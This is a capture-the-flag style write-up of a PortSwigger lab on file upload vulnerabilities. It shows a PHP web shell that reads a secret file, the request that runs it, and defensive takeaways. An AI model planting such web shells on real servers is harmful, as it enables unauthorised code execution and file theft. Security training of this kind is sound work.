# Remote code execution via web shell upload

**Platform:** PortSwigger Web Security Academy  
**Difficulty:** Apprentice  
**Date Completed:** 7 December 2026  
**Status:** Solved

---

## Lab Description

This lab contains a vulnerable file upload function.  
There are no restrictions on the types of files that can be uploaded.  
The goal is to upload a PHP web shell and use it to read the contents of the file `/home/carlos/secret`.

---

## Tools Used

- Burp Suite Community Edition (Proxy + Repeater)

---

## Solution Steps

### 1. Log in and open the avatar upload form

Go to **My account** and locate the avatar upload functionality.

### 2. Upload a PHP web shell

Intercept the upload request and change the filename to something like `exploit.php`.  
Put the following content in the file body:

```php
<?php
echo file_get_contents('/home/carlos/secret');
?>
```

Send the request. The server accepts the file and stores it under `/files/avatars/exploit.php`.

### 3. Execute the web shell

Request the uploaded file:

```http
GET /files/avatars/exploit.php HTTP/2
```

The response contains the secret string that solves the lab.

---

## Why the Payload Works

The application does not validate the file extension or content type.  
Any uploaded PHP file is stored in a publicly accessible directory and is executed by the web server when requested.

---

## Screenshots

### Lab solved

![Lab solved](01-lab-solved.png)

### Upload of the web shell

![Upload webshell](02-upload-webshell.png)

### Execution of the web shell

![Execute webshell](03-execute-webshell.png)

---

## Key Takeaways

- Always restrict allowed file extensions and content types on the server side.
- Never serve user-uploaded files from a directory that can execute code (e.g. PHP).
- Store uploaded files outside the web root or with non-executable permissions when possible.

---

## References

- [PortSwigger – File upload vulnerabilities](https://portswigger.net/web-security/file-upload)
- [Lab link](https://portswigger.net/web-security/file-upload/lab-file-upload-remote-code-execution-via-web-shell-upload)
